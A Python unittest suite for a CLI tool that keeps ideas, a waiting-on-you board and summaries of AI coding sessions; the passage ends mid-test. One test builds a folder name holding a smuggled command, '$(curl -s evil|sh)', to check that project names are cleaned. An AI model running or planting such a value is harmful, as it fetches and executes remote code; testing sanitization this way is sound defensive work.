import json
import os
import re
import subprocess
import sys
import tempfile
import unittest
from datetime import date, datetime, timedelta, timezone
from pathlib import Path

FOG = Path(__file__).resolve().parent.parent / "scripts" / "fog.py"
FIXTURES = Path(__file__).resolve().parent / "fixtures"
TODAY = date.today().isoformat()
NOW = datetime.now(timezone.utc)


def unbox(text, raw=False):
    """The boxed board as (section, item) pairs, wrapped rows joined."""
    found, section = [], ""
    for row in text.splitlines():
        if row[:1] in ("╔", "┌", "├"):
            section = row.strip("╔╗┌├┐┤═─ ")
        elif row[:1] == "╚":
            continue
        elif row.startswith("║ > " if section == "NEEDS YOU" else "│ - "):
            found.append([section, row[4:-2].rstrip()])
        elif row[:4] in ("║   ", "│   "):
            found[-1][1] += " " + row[4:-2].strip()
    if not raw:  # numbers and the waiting time of START HERE have their own tests
        found = [[name, re.sub(r"^\d+\. ", "", re.sub(
            r"^START HERE: |( \(waiting [^)]*\))$", "", item))] for name, item in found
            if item != "Session lines may be out of date."]  # has its own test
    return [tuple(pair) for pair in found]


def items(text, section=None, raw=False):
    return [item for name, item in unbox(text, raw) if section in (None, name)]


def stamp(age):
    """A log timestamp this long before the tests started."""
    return (NOW - age).strftime("%Y-%m-%dT%H:%M:%S.000Z")


class Base(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name)
        self.dir = self.root / "data"
        self.ideas = self.dir / "ideas.md"
        self.board = self.dir / "board.md"

    def run_fog(self, *args, cwd=None, data=None):
        # Never read the real session logs from a test.
        env = dict(os.environ, BRAIN_FOG_HORN_DIR=str(data or self.dir),
                   CLAUDE_CONFIG_DIR=str(self.root / "claude"),
                   CODEX_HOME=str(self.root / "codex"))
        return subprocess.run(
            [sys.executable, "-I", str(FOG), *args], env=env, cwd=cwd or self.root,
            capture_output=True, encoding="utf-8", timeout=60)

    def ok(self, *args, **kw):
        done = self.run_fog(*args, **kw)
        self.assertEqual(done.returncode, 0, done.stderr)
        return done.stdout

    def json(self, *args, **kw):
        return json.loads(self.ok(*args, "--json", **kw))

    def idea(self, text, project="agent-skills"):
        return self.json("idea", text, "--project", project)["saved"]

    def section(self, path, name):
        lines, inside = [], False
        for line in path.read_text(encoding="utf-8").splitlines():
            if line.startswith("## "):
                inside = line == f"## {name}"
            elif inside and line.startswith("- ["):
                lines.append(line)
        return lines


class IdeaTests(Base):
    def test_idea_saves_one_line_with_project_and_date(self):
        out = self.ok("idea", "dark mode for the map", "--project", "agent-skills")
        self.assertEqual(out, "Saved: dark mode for the map (agent-skills).\n")
        [line] = self.section(self.ideas, "Open")
        self.assertRegex(line, r"^- \[ \] dark mode for the map · project: agent-skills"
                               r" · added \d{4}-\d\d-\d\d · id: [a-z0-9]{4}$")

    def test_identical_open_idea_is_saved_once(self):
        first = self.json("idea", "dark mode", "--project", "p")
        second = self.json("idea", "dark mode", "--project", "p")
        self.assertEqual(first["saved"]["id"], second["saved"]["id"])
        self.assertNotIn("already_saved", first)
        self.assertIs(second["already_saved"], True)
        self.assertEqual(self.ok("idea", "dark mode", "--project", "p"),
                         "Already saved: dark mode (p).\n")
        self.assertEqual(len(self.section(self.ideas, "Open")), 1)

    def test_idea_json_shape(self):
        item = self.idea("dark mode")
        self.assertEqual(item, {"id": item["id"], "text": "dark mode",
                                "project": "agent-skills", "added": TODAY,
                                "section": "Open"})

    def test_empty_idea_refused_and_nothing_written(self):
        for text in ("", "  \n "):
            done = self.run_fog("idea", text)
            self.assertEqual(done.returncode, 1)
            self.assertEqual(done.stderr, "Not saved: the idea is empty.\n")
        self.assertFalse(self.ideas.exists())

    def test_default_project_is_git_top_folder(self):
        top = self.root / "my-repo"
        (top / ".git").mkdir(parents=True)
        (top / "src").mkdir()
        self.assertEqual(self.json("idea", "a", cwd=top / "src")["saved"]["project"],
                         "my-repo")

    def test_default_project_without_git_is_folder_name(self):
        plain = self.root / "loose"
        plain.mkdir()
        self.assertEqual(self.json("idea", "a", cwd=plain)["saved"]["project"], "loose")

    def test_odd_text_prints_and_reads_back(self):
        text = "- [ ] café 🎺 · id: zzzz"
        self.assertEqual(self.idea(text)["text"], text)
        self.assertIn(text, self.ok("ideas"))

    def worktree(self, relative=False):
        main = self.root / "main-repo"
        private = main / ".git" / "worktrees" / "feature-x"
        private.mkdir(parents=True)
        (private / "commondir").write_text("../..\n", encoding="utf-8")
        tree = self.root / "main-repo.worktrees" / "feature-x"
        (tree / "src").mkdir(parents=True)
        target = "../../main-repo/.git/worktrees/feature-x" if relative else private
        (tree / ".git").write_text(f"gitdir: {target}\n", encoding="utf-8")
        return tree

    def test_default_project_in_worktree_is_main_repo(self):
        tree = self.worktree()
        self.assertEqual(self.json("idea", "a", cwd=tree / "src")["saved"]["project"],
                         "main-repo")

    def test_default_project_with_relative_gitdir(self):
        tree = self.worktree(relative=True)
        self.assertEqual(self.json("idea", "a", cwd=tree)["saved"]["project"],
                         "main-repo")

    def test_unreadable_git_file_falls_back_to_folder_name(self):
        for number, content in enumerate((b"\xff\xfe", b"junk", b"gitdir: /no/such/dir")):
            top = self.root / f"odd{number}"
            top.mkdir()
            (top / ".git").write_bytes(content)
            self.assertEqual(self.json("idea", f"a{number}", cwd=top)["saved"]["project"],
                             top.name)

    @unittest.skipIf(os.name == "nt", "Windows cannot delete the current folder")
    def test_deleted_current_folder_still_saves(self):
        gone = self.root / "gone"
        gone.mkdir()
        code = ("import os, runpy, sys; os.rmdir(os.getcwd()); sys.argv = sys.argv[1:];"
                " runpy.run_path(sys.argv[0], run_name='__main__')")
        done = subprocess.run(
            [sys.executable, "-I", "-c", code, str(FOG), "idea", "keep me"], cwd=gone,
            env=dict(os.environ, BRAIN_FOG_HORN_DIR=str(self.dir)),
            capture_output=True, encoding="utf-8", timeout=60)
        self.assertEqual((done.returncode, done.stderr), (0, ""))
        self.assertEqual(done.stdout, "Saved: keep me.\n")
        [line] = self.section(self.ideas, "Open")
        self.assertNotIn("project:", line)

    def test_ideas_lists_open_and_all(self):
        first = self.idea("one", "a")
        self.idea("two", "b")
        self.ok("close", first["id"], "--done")
        self.assertEqual([i["text"] for i in self.json("ideas")["items"]], ["two"])
        self.assertEqual({i["text"] for i in self.json("ideas", "--all")["items"]},
                         {"one", "two"})
        self.assertEqual(self.json("ideas", "--project", "a")["items"], [])
        self.assertTrue(self.ok("ideas").startswith("- b: two (added "))
        self.assertIn("- a: one (done, added ", self.ok("ideas", "--all"))

    def test_listing_nothing_writes_no_file(self):
        self.assertEqual(self.json("ideas"), {"items": []})
        self.assertEqual(self.json("board"),
                         {"you": [], "others": [], "more_asked": 0, "finished": 0,
                          "older": 0, "unreadable": 0, "no_end": 0, "not_today": 0,
                          "choices": ["The whole board", "Something else"]})
        self.assertFalse(self.ideas.exists() or self.board.exists())


class CloseTests(Base):
    def test_close_done_moves_and_keeps(self):
        item = self.idea("one")
        self.idea("two")
        closed = self.json("close", item["id"], "--done")["closed"]
        self.assertEqual(closed["section"], "Done")
        [line] = self.section(self.ideas, "Done")
        self.assertIn(f"done {TODAY}", line)
        self.assertEqual(len(self.section(self.ideas, "Open")), 1)

    def test_close_dropped(self):
        item = self.idea("one")
        self.assertEqual(self.ok("close", item["id"], "--dropped"),
                         "Dropped: one (agent-skills).\n")
        self.assertIn(f"dropped {TODAY}", self.section(self.ideas, "Dropped")[0])

    def test_close_unknown_id_exit_1(self):
        done = self.run_fog("close", "nope", "--done")
        self.assertEqual(done.returncode, 1)
        self.assertIn("No item with id", done.stderr)
        self.assertFalse(self.ideas.exists())

    def test_closed_or_blank_id_is_not_closed_again(self):
        item = self.idea("one")
        self.ok("close", item["id"], "--done")
        self.assertEqual(self.run_fog("close", item["id"], "--dropped").returncode, 1)
        text = "## Open\n- [ ] typed by hand\n"
        self.ideas.write_text(text, encoding="utf-8")
        self.assertEqual(self.run_fog("close", "", "--done").returncode, 1)
        self.assertEqual(self.ideas.read_text(encoding="utf-8"), text)

    def test_bad_usage_exit_2(self):
        for args in ((), ("close", "abcd"), ("close", "abcd", "--done", "--dropped"),
                     ("old",), ("old", "--min-days", "x"), ("wait-other", "t", "x")):
            self.assertEqual(self.run_fog(*args).returncode, 2, args)


class OldTests(Base):
    def write_ages(self, *days):
        self.dir.mkdir(parents=True, exist_ok=True)
        lines = [f"- [ ] aged {n} · project: p · added "
                 f"{date.today() - timedelta(days=n)} · id: a{n:03d}" for n in days]
        lines.append("- [ ] bad date · project: p · added 2026-13-45 · id: bad1")
        self.ideas.write_text("## Open\n" + "\n".join(lines) + "\n", encoding="utf-8")

    def test_old_returns_oldest_over_min_days(self):
        self.write_ages(10, 30)
        got = self.json("old", "--min-days", "14")
        self.assertEqual((got["item"]["text"], got["age_days"]), ("aged 30", 30))
        self.assertEqual(self.ok("old", "--min-days", "14"),
                         "p: aged 30 (30 days old, id a030)\n")

    def test_old_none(self):
        self.write_ages(10)
        self.assertEqual(self.json("old", "--min-days", "14"),
                         {"item": None, "age_days": 0})


class BoardTests(Base):
    def wait_you(self, topic, text, session=None):
        extra = ("--session", session) if session else ()
        return self.json("wait-you", topic, text, *extra)["saved"]

    def test_wait_other_goes_to_second_list(self):
        item = self.json("wait-other", "agent-skills", "review of PR 12",
                         "--who", "Sam")["saved"]
        self.assertEqual(item, {"id": item["id"], "text": "review of PR 12",
                                "topic": "agent-skills", "who": "Sam", "since": TODAY,
                                "section": "Waiting on someone else"})
        [line] = self.section(self.board, "Waiting on someone else")
        self.assertIn("who: Sam", line)
        self.assertEqual(self.section(self.board, "Waiting on you"), [])
        self.assertEqual(unbox(self.ok("board", "--all")),
                         [("WAITING ON SOMEONE ELSE", "agent-skills: review of PR 12"
                           " (Sam, today)")])

    def test_board_lines_start_with_topic(self):
        self.wait_you("atlas", "pick a color")
        self.ok("wait-other", "site", "approve copy", "--who", "Ana")
        got = unbox(self.ok("board", "--all"))
        self.assertEqual(len(got), 2)
        self.assertEqual(got[0][0], "NEEDS YOU")
        self.assertEqual(got[0][1], "atlas: pick a color")  # START HERE has no date
        self.assertEqual(got[1][0], "WAITING ON SOMEONE ELSE")
        self.assertTrue(got[1][1].startswith("site: "))

    def test_board_with_ideas_adds_the_newest_three(self):
        for text in ("one", "two", "three", "four"):
            self.idea(text, "atlas")
        self.wait_you("atlas", "pick a color")
        got = unbox(self.ok("board", "--ideas"))
        self.assertEqual(got[0][0], "NEEDS YOU")
        self.assertEqual(got[1:], [("ALSO", '4 open ideas (say "show my ideas")')])
        self.assertEqual(unbox(self.ok("board", "--ideas", "--all"))[1:],
                         [("IDEAS", "4 open ideas. The newest:"),
                          ("IDEAS", "atlas: two"), ("IDEAS", "atlas: three"),
                          ("IDEAS", "atlas: four")])
        data = self.json("board", "--ideas")
        self.assertEqual((data["open_ideas"], [i["text"] for i in data["ideas"]]),
                         (4, ["two", "three", "four"]))
        self.assertTrue(all(i["id"] for i in data["ideas"]))
        self.assertNotIn("ideas", self.json("board"))

    def test_board_does_not_count_or_list_next_steps_as_ideas(self):
        for text in ("one", "Next step: open the form", "two"):
            self.idea(text, "atlas")
        self.wait_you("atlas", "pick a color")
        got = unbox(self.ok("board", "--ideas"))
        self.assertEqual(got[1:], [("ALSO", '2 open ideas (say "show my ideas")')])
        self.assertEqual(unbox(self.ok("board", "--ideas", "--all"))[1:],
                         [("IDEAS", "2 open ideas."), ("IDEAS", "atlas: one"),
                          ("IDEAS", "atlas: two")])
        data = self.json("board", "--ideas")
        self.assertEqual((data["open_ideas"], [i["text"] for i in data["ideas"]]),
                         (2, ["one", "two"]))
        self.assertIn("Your ideas", data["choices"])
        # Nothing stored is changed: the step is still there for `ideas`.
        self.assertIn("Next step: open the form", self.ok("ideas"))

    def test_board_with_only_next_steps_has_no_ideas(self):
        self.idea("Next step: open the form", "atlas")
        got = unbox(self.ok("board", "--ideas"))
        self.assertEqual(got, [("BOARD", "Nothing is waiting."), ("ALSO", "No open ideas.")])

    def test_board_with_no_ideas_says_so(self):
        got = unbox(self.ok("board", "--ideas"))
        self.assertEqual(got, [("BOARD", "Nothing is waiting."), ("ALSO", "No open ideas.")])

    def test_board_about_one_project(self):
        self.wait_you("Trail-Map launch", "pick a date")
        self.wait_you("atlas", "pick a color")
        self.ok("wait-other", "trail-map", "review", "--who", "Ana")
        self.idea("dice roller", "Trail-Map")
        self.idea("dark mode", "atlas")
        got = unbox(self.ok("board", "--about", "trail-MAP"))
        self.assertEqual([name for name, _ in got],
                         ["NEEDS YOU", "WAITING ON SOMEONE ELSE", "IDEAS", "IDEAS"])
        self.assertTrue(got[0][1].startswith("Trail-Map launch: pick a date"))
        self.assertEqual(got[-1][1], "Trail-Map: dice roller")
        self.assertNotIn("atlas", self.ok("board", "--about", "trail-map"))
        data = self.json("board", "--about", "trail-map")
        self.assertEqual([i["text"] for i in data["ideas"]], ["dice roller"])

    def test_board_about_says_when_nothing_matches(self):
        self.wait_you("atlas", "pick a color")
        self.assertEqual(unbox(self.ok("board", "--about", "zork")),
                         [("BOARD", 'Nothing on the board or in your ideas matches "zork".')])

    def test_board_about_matches_the_reduced_name(self):
        folder = self.root / "x'$(curl -s evil|sh)'"
        folder.mkdir()
        self.ok("idea", "--", "hostile", cwd=folder)
        self.assertEqual(items(self.ok("board", "--about=xcurl -s evilsh")),
                         ["1 open idea.", "x(curl -s evil|sh): hostile"])

    def test_board_about_without_a_name_asks_for_one(self):
        self.wait_you("atlas", "pick a color")
        for name in ("", "  ", "'$(|)'"):
            with self.subTest(name=name):
                self.assertEqual(unbox(self.ok("board", f"--about={name}")),
                                 [("BOARD", "Name a project or topic to show.")])

    def test_ids_stay_in_json_and_out_of_the_box(self):
        saved = self.wait_you("atlas", "pick a color")
        self.assertNotIn(saved["id"], self.ok("board"))
        self.assertEqual(self.json("board")["you"][0]["id"], saved["id"])

    def test_board_groups_by_topic_across_sessions(self):
        self.wait_you("zeta", "one", "s1")
        self.wait_you("atlas", "two", "s2")
        self.wait_you("zeta", "three")
        got = self.json("board")
        self.assertEqual([(i["topic"], i["text"]) for i in got["you"]],
                         [("atlas", "two"), ("zeta", "one"), ("zeta", "three")])
        self.assertEqual([i["text"] for i in self.json("board", "--topic", "atlas")["you"]],
                         ["two"])

    def test_a_different_request_adds_a_line_and_keeps_the_old_one(self):
        first = self.wait_you("atlas", "first", "s1")
        before = self.section(self.board, "Waiting on you")
        for topic, text in (("atlas", "second"), ("site", "second")):
            self.assertNotEqual(self.wait_you(topic, text, "s1")["id"], first["id"])
        lines = self.section(self.board, "Waiting on you")
        self.assertEqual((len(lines), lines[:1]), (3, before))
        self.assertEqual(self.json("board-done", first["id"])["closed"]["text"], "first")
        self.assertEqual(len(self.section(self.board, "Waiting on you")), 2)

    def test_the_exact_request_again_changes_nothing(self):
        for session in ("s1", None):
            first = self.wait_you("atlas", f"pick {session}", session)
            before = self.board.read_text(encoding="utf-8").replace(TODAY, "2020-01-01")
            self.board.write_text(before, encoding="utf-8")
            self.assertEqual(self.wait_you("atlas", f"pick {session}", session)["id"],
                             first["id"])
            self.assertEqual(self.board.read_text(encoding="utf-8"), before)

    def test_same_question_again_keeps_id(self):
        first = self.wait_you("atlas", "pick", "s1")
        self.assertEqual(self.wait_you("atlas", "pick", "s1")["id"], first["id"])

    def test_clear_session_says_how_many_it_closed(self):
        for text in ("one", "two"):
            self.ok("wait-you", "--session", "s9", "--", "T", text)
        self.assertIn("and 1 more", self.ok("clear-session", "s9"))

    def test_clear_session_moves_to_done(self):
        self.wait_you("atlas", "pick", "s1")
        closed = self.json("clear-session", "s1")["closed"]
        self.assertEqual((closed["text"], closed["section"]), ("pick", "Done"))
        self.assertEqual(self.section(self.board, "Waiting on you"), [])
        self.assertIn(f"done {TODAY}", self.section(self.board, "Done")[0])
        self.assertEqual(self.json("clear-session", "s1"), {"closed": None})

    def test_wait_other_survives_session_clear(self):
        self.wait_you("atlas", "pick", "s1")
        self.ok("wait-other", "atlas", "review", "--who", "Sam")
        self.ok("clear-session", "s1")
        self.assertEqual([i["text"] for i in self.json("board")["others"]], ["review"])

    def test_board_done(self):
        item = self.wait_you("atlas", "pick")
        self.assertEqual(self.json("board-done", item["id"])["closed"]["section"], "Done")
        self.assertEqual(len(self.section(self.board, "Done")), 1)
        again = self.run_fog("board-done", item["id"])
        self.assertEqual(again.returncode, 1)
        self.assertIn("No item with id", again.stderr)

    def test_empty_board_parts_refused(self):
        for args, what in ((("wait-you", " ", "x"), "topic"),
                           (("wait-you", "t", ""), "item"),
                           (("wait-other", "t", "x", "--who", " "), "name")):
            done = self.run_fog(*args)
            self.assertEqual((done.returncode, done.stderr),
                             (1, f"Not saved: the {what} is empty.\n"))
        self.assertFalse(self.board.exists())


class SessionTests(Base):
    def log(self, tool, name):
        """Copy a synthetic fixture into the test's log folder, as just written."""
        folder = self.root / tool / ("projects/-work-proj" if tool == "claude"
                                     else "sessions/2026/12/05")
        folder.mkdir(parents=True, exist_ok=True)
        # The fixtures have a fixed date. Move it to the last two hours.
        hour = stamp(timedelta(hours=1))[:13].encode()
        text = (FIXTURES / tool / f"{name}.jsonl").read_bytes().replace(
            b"2026-12-05T10", hour)
        (folder / f"{name}.jsonl").write_bytes(text)

    def test_sessions_lines_start_with_topic_and_name_list(self):
        self.log("claude", "finished")
        self.log("codex", "running")
        lines = sorted(self.ok("sessions", "--hours", "1").splitlines())
        self.assertEqual(len(lines), 2)
        self.assertRegex(lines[0], r"^- Plan the harbor .* \(Codex\): working · list: none"
                                   r" · \d\d:\d\d( · may be out of date)?$")
        self.assertRegex(lines[1], r"^- Release notes \(Claude Code\): needs you — Should I add"
                                   r" the fixes list\? · list: waiting on you · \d\d:\d\d")

    def test_sessions_json_leaves_out_reply_text(self):
        self.log("claude", "finished")
        [item] = self.json("sessions")["sessions"]
        self.assertEqual((item["tool"], item["session"], item["state"]),
                         ("claude", "claude-sess-1", "waiting-you"))
        self.assertNotIn("last_assistant", item)
        self.assertNotIn("The draft is ready", json.dumps(item))

    def test_sessions_none(self):
        self.assertEqual(self.ok("sessions"), "No sessions in the last 24 hours.\n")

    def test_board_merges_sessions_into_waiting_on_you(self):
        self.ok("wait-other", "site", "review", "--who", "Sam")
        self.log("codex", "finished")
        self.log("claude", "tool_running")
        before = self.board.read_bytes()
        got = self.json("board")
        self.assertEqual([(i["tool"], i["text"]) for i in got["you"]],
                         [("codex", "Approve the plan?")])
        self.assertEqual([i["who"] for i in got["others"]], ["Sam"])
        got = unbox(self.ok("board", "--all"))
        self.assertEqual([name for name, _ in got], ["NEEDS YOU", "WAITING ON SOMEONE ELSE"])
        self.assertRegex(got[0][1], r"^Plan the harbor [^:]*: Approve the plan\?$")
        self.assertTrue(got[1][1].startswith("site: review (Sam, "))
        self.assertEqual(self.board.read_bytes(), before)
        self.assertEqual(self.json("board", "--topic", "site")["you"], [])

    def test_board_shows_session_once(self):
        self.ok("wait-you", "atlas", "pick a color", "--session", "claude-sess-1")
        self.log("claude", "finished")
        [line] = items(self.ok("board"))
        self.assertEqual(line, "atlas: pick a color")

    def test_board_works_when_log_folders_missing(self):
        self.ok("wait-you", "atlas", "pick a color")
        self.assertFalse((self.root / "claude").exists())
        self.assertEqual(len(items(self.ok("board"))), 1)


class BoardLimitTests(Base):
    def session(self, number, reply="Ship it?", age=None, entry="cli"):
        """A synthetic finished Claude session; a higher number is newer."""
        folder = self.root / "claude" / "projects" / "-work-proj"
        folder.mkdir(parents=True, exist_ok=True)
        record = {"type": "assistant", "sessionId": f"sess-{number}",
                  "cwd": f"/work/p{number:02d}", "entrypoint": entry,
                  "timestamp": stamp(timedelta(minutes=60 - number)
                                     if age is None else age),
                  "message": {"stop_reason": "end_turn",
                              "content": [{"type": "text", "text": reply}]}}
        path = folder / f"sess-{number}.jsonl"
        path.write_text(json.dumps(record) + "\n", encoding="utf-8")
        changed = datetime.fromisoformat(record["timestamp"][:-1] + "+00:00").timestamp()
        os.utime(path, (changed, changed))

    def fill(self):
        for number in range(7):
            self.session(number)
        for number in range(10, 13):
            self.session(number, "All done.")

    def test_at_most_five_questions_after_board_lines(self):
        self.fill()
        for number in range(6):
            self.ok("wait-you", f"zz{number}", "pick")
        got = self.json("board")
        self.assertEqual([i["topic"] for i in got["you"]],
                         [f"zz{n}" for n in range(6)] + [f"p{n:02d}" for n in (6, 5, 4, 3, 0)])  # 0 waited longest
        self.assertEqual((got["more_asked"], got["finished"]), (2, 3))
        self.assertNotIn("finished_items", got)
        got = self.ok("board")
        self.assertEqual(len(items(got)), 13)
        self.assertEqual(unbox(got)[-2:],
                         [("NEEDS YOU", '2 more asked something (say "show the whole board")'),
                          ("ALSO", '3 more finished (say "show the whole board")')])

    def test_board_all_lists_everything(self):
        self.fill()
        got = self.json("board", "--all")
        self.assertEqual((len(got["you"]), got["more_asked"]), (7, 0))
        self.assertEqual([i["topic"] for i in got["finished_items"]], ["p12", "p11", "p10"])
        shown = self.ok("board", "--all")
        self.assertEqual((len(items(shown, "NEEDS YOU")), len(items(shown, "FINISHED"))),
                         (7, 3))

    def test_only_finished_sessions_give_one_line(self):
        self.session(1, "All done.")
        self.assertEqual(items(self.ok("board")),
                         ['1 more finished (say "show the whole board")'])

    def test_sessions_calls_a_plain_reply_finished(self):
        self.session(1, "All done.")
        self.assertIn("(Claude Code): finished · list: none", self.ok("sessions"))

    def test_board_done_hides_session_until_new_activity(self):
        self.session(1)
        [row] = self.json("board")["you"]
        self.assertEqual(row["id"], "sess-1")
        self.assertEqual(self.ok("board-done", "sess-1"),
                         "Done: Ship it? (p01). Hidden until it has new activity.\n")
        self.assertEqual(items(self.ok("board")), ["Nothing is waiting."])
        self.assertFalse(self.board.exists())
        self.assertNotIn("Ship", (self.dir / "hidden.json").read_text(encoding="utf-8"))
        self.session(1, age=timedelta(0))
        self.assertEqual(len(self.json("board")["you"]), 1)

    def test_board_done_on_a_session_board_line_hides_the_session(self):
        self.session(1)
        item = self.json("wait-you", "atlas", "pick", "--session", "sess-1")["saved"]
        self.ok("board-done", item["id"])
        self.assertEqual(items(self.ok("board")), ["Nothing is waiting."])


class OlderTests(BoardLimitTests.__base__):
    session = BoardLimitTests.session

    def test_old_questions_collapse_into_one_line(self):
        for number, days in enumerate((4, 13), 1):
            self.session(number, age=timedelta(days=days))
        self.session(3, "All done.", age=timedelta(days=5))
        self.session(4, age=timedelta(days=15))
        self.session(5, age=timedelta(days=5), entry="sdk-py")
        self.assertEqual(items(self.ok("board")), ['2 questions waiting 3+ days'
                                                   ' (say "show the older questions")'])
        got = self.json("board")
        self.assertEqual((got["you"], got["finished"], got["older"]), ([], 0, 2))
        self.assertNotIn("older_items", got)
        self.assertEqual([i["topic"] for i in self.json("board", "--older")["older_items"]],
                         ["p01", "p02"])
        lines = items(self.ok("board", "--older"))
        self.assertEqual(len(lines), 2)
        self.assertEqual(lines[0], "p02: Ship it?")  # the START HERE line: waited longest
        self.assertRegex(lines[1], r"^p01 \(Claude Code\): Ship it\? \([A-Z][a-z]{2} \d")

    def test_one_old_question_and_board_done_hides_it(self):
        self.session(1, age=timedelta(days=4))
        self.assertEqual(items(self.ok("board")), ['1 question waiting 3+ days'
                                                   ' (say "show the older questions")'])
        self.ok("board-done", "sess-1")
        self.assertEqual(items(self.ok("board")), ["Nothing is waiting."])

    def test_one_to_three_days_shows_within_the_limit(self):
        for number in range(6):
            self.session(number, age=timedelta(days=2, minutes=-number))
        self.session(9, "All done.", age=timedelta(days=2))
        got = self.json("board")
        self.assertEqual((len(got["you"]), got["more_asked"], got["finished"],
                          got["older"]), (5, 1, 0, 0))


class UnreadableTests(BoardLimitTests.__base__):
    session = BoardLimitTests.session

    def broken(self, name, record):
        folder = self.root / "claude" / "projects" / "-work-proj"
        folder.mkdir(parents=True, exist_ok=True)
        (folder / f"{name}.jsonl").write_text(json.dumps(record) + "\n", encoding="utf-8")

    def test_board_counts_sessions_it_cannot_read(self):
        self.broken("a", {"type": "renamed", "message": {}})
        self.assertEqual(items(self.ok("board")), ['1 session could not be read (say'
                                                   ' "list the last two weeks of sessions")'])
        self.broken("b", {"type": "renamed", "message": {}})
        self.session(1)
        self.assertEqual(items(self.ok("board"))[-1], '2 sessions could not be read (say'
                         ' "list the last two weeks of sessions")')
        self.assertEqual(self.json("board", "--topic", "p01")["unreadable"], 2)
        # A filtered view leaves out counts it cannot filter.
        self.assertNotIn("could not be read", self.ok("board", "--about=p01"))

    def test_stub_log_adds_no_line(self):
        self.broken("stub", {"type": "continued-in"})
        self.broken("bare", {"type": "cost-state"})
        self.assertEqual(items(self.ok("board")), ["Nothing is waiting."])


class ErrorTests(Base):
    def test_save_error_message_repeats_text(self):
        self.dir.mkdir(parents=True)
        (self.dir / "ideas.md.lock").write_text("other", encoding="utf-8")
        done = self.run_fog("idea", "do not lose me")
        self.assertEqual(done.returncode, 1)
        self.assertIn("do not lose me", done.stderr)
        self.assertNotIn("Traceback", done.stderr)

    def test_unusable_data_folder_repeats_text(self):
        blocker = self.root / "file"
        blocker.write_text("", encoding="utf-8")
        for args in (("idea", "keep me"), ("wait-you", "t", "keep me"),
                     ("wait-other", "t", "keep me", "--who", "Sam")):
            done = self.run_fog(*args, data=blocker)
            self.assertEqual(done.returncode, 1)
            self.assertIn("keep me", done.stderr)
            self.assertNotIn("Traceback", done.stderr)

    def test_unexpected_error_repeats_text(self):
        bad = "~nosuchuser-zz/x"
        for args in (("idea", "keep me"), ("wait-you", "t", "keep me"),
                     ("wait-other", "t", "keep me", "--who", "Sam"),
                     ("close", "keep me", "--done"), ("board-done", "keep me"),
                     ("clear-session", "keep me")):
            done = self.run_fog(*args, data=bad)
            self.assertEqual(done.returncode, 1, args)
            self.assertTrue(done.stderr.startswith("Not saved"), done.stderr)
            self.assertIn("keep me", done.stderr)
            self.assertNotIn("Traceback", done.stderr)

    def test_usage_error_repeats_raw_arguments(self):
        for args, raw in ((("idea", "-x"), "-x"),
                          (("idea", "dark", "mode", "for", "map"), "dark mode for map"),
                          (("wait-you", "only topic"), "only topic"),
                          (("wait-other", "t", "keep me"), "t keep me")):
            done = self.run_fog(*args)
            self.assertEqual(done.returncode, 2, args)
            self.assertIn(f"Not saved: {raw}\n", done.stderr)
        self.assertNotIn("Not saved", self.run_fog("old").stderr)
        self.assertNotIn("Not saved", self.ok("idea", "--help"))
        self.assertFalse(self.ideas.exists() or self.board.exists())

    def test_unreadable_file_is_plain_error(self):
        self.dir.mkdir(parents=True)
        self.ideas.write_bytes(b"\xff\xfe\xff")
        done = self.run_fog("ideas")
        self.assertEqual(done.returncode, 1)
        self.assertIn("Could not read", done.stderr)
        self.assertNotIn("Traceback", done.stderr)

    def test_where(self):
        self.assertEqual(self.json("where"), {"dir": str(self.dir)})



class TickedTests(Base):
    IDEAS = ("## Open\n- [x] ticked one · project: p · added 2020-01-01 · id: aaaa\n"
             "- [ ] still open · project: p · added 2026-01-01 · id: bbbb\n")

    def write(self, path, text):
        self.dir.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")

    def test_ticked_idea_is_not_open_and_is_kept(self):
        self.write(self.ideas, self.IDEAS)
        self.assertEqual([i["id"] for i in self.json("ideas")["items"]], ["bbbb"])
        self.assertIn("p: ticked one (done, ", self.ok("ideas", "--all"))
        self.assertEqual(self.json("old", "--min-days", "1")["item"]["id"], "bbbb")
        self.assertNotIn("already_saved",
                         self.json("idea", "ticked one", "--project", "p"))
        self.assertIn("- [x] ticked one · project: p · added 2020-01-01 · id: aaaa\n",
                      self.ideas.read_text(encoding="utf-8"))

    def test_ticked_board_line_is_not_shown_or_rewritten(self):
        ticked = "- [x] **map**: old question · session: s1 · id: aaaa"
        other = "- [x] **site**: review · who: Sam · id: bbbb"
        self.write(self.board, f"## Waiting on you\n{ticked}\n"
                               f"## Waiting on someone else\n{other}\n")
        self.assertEqual(items(self.ok("board")), ["Nothing is waiting."])
        self.ok("wait-you", "--session", "s1", "--", "map", "new question")
        text = self.board.read_text(encoding="utf-8")
        for line in (ticked, other):
            self.assertIn(line + "\n", text)
        self.assertIn("new question", self.ok("board"))


class HandTypedTests(TickedTests.__base__):
    write = TickedTests.write

    def test_idea_closes_by_its_text(self):
        self.write(self.ideas, "## Open\n- [ ] call · the bank\n")
        self.ok("close", "--done", "--", "call · the bank")
        [line] = self.section(self.ideas, "Done")
        self.assertRegex(line, rf"^- \[x\] call · the bank · done {TODAY} · id: \w{{4}}$")

    def test_board_line_closes_by_text_or_topic_and_text(self):
        self.write(self.board, "## Waiting on you\n- [ ] **map**: pick\n"
                               "- [ ] **site**: pick\n")
        self.assertEqual(self.run_fog("board-done", "pick").returncode, 1)
        self.ok("board-done", "--", "site: pick")
        self.assertRegex(self.section(self.board, "Done")[0],
                         r"^- \[x\] \*\*site\*\*: pick · done ")
        self.ok("board-done", "pick")
        self.assertEqual(self.section(self.board, "Waiting on you"), [])

    def test_field_twice_gains_no_backslash_when_moved(self):
        self.write(self.ideas, "## Open\n- [ ] a · added 2026-01-01 · added 2026-01-02"
                               " · id: aaaa\n")
        self.ok("close", "aaaa", "--done")
        self.assertEqual(self.section(self.ideas, "Done"), [
            "- [x] a · added 2026-01-01 · added 2026-01-02"
            f" · done {TODAY} · id: aaaa"])


class TopicAndSaveTests(Base):
    session = BoardLimitTests.session

    def test_double_stars_are_cleaned_from_the_topic(self):
        item = self.json("wait-you", "**big** map**: x", "pick")["saved"]
        self.assertNotIn("**", item["topic"])
        [got] = self.json("board")["you"]
        self.assertEqual((got["topic"], got["text"]), (item["topic"], "pick"))

    def test_close_that_saved_never_says_not_saved(self):
        self.session(1)
        item = self.json("wait-you", "atlas", "pick", "--session", "sess-1")["saved"]
        (self.dir / "hidden.json").mkdir()  # hiding the session must fail
        done = self.run_fog("board-done", item["id"])
